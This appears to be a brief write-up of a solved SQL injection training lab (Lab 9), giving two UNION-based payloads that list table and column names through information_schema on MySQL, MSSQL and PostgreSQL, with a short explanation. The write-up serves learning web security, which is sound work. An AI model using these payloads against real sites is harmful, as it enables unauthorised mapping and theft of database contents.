# Lab 9 — SQL Injection: SQL injection attack, listing the database contents on non-Oracle databases

**Level:** Practitioner | **Status:** Solved

## Payload

```
' UNION SELECT table_name, NULL FROM information_schema.tables--
' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name='users'--
```

First enumerate table names, then column names for the interesting table.

## Why it worked

`information_schema` is a standard metadata schema built into MySQL, MSSQL, and PostgreSQL that lists every table and column in the database — lets you map out the schema before extracting any real data.

---

[← Lab 8](./lab-08.md) · [All SQL injection labs](./README.md) · [Lab 10 →](./lab-10.md)
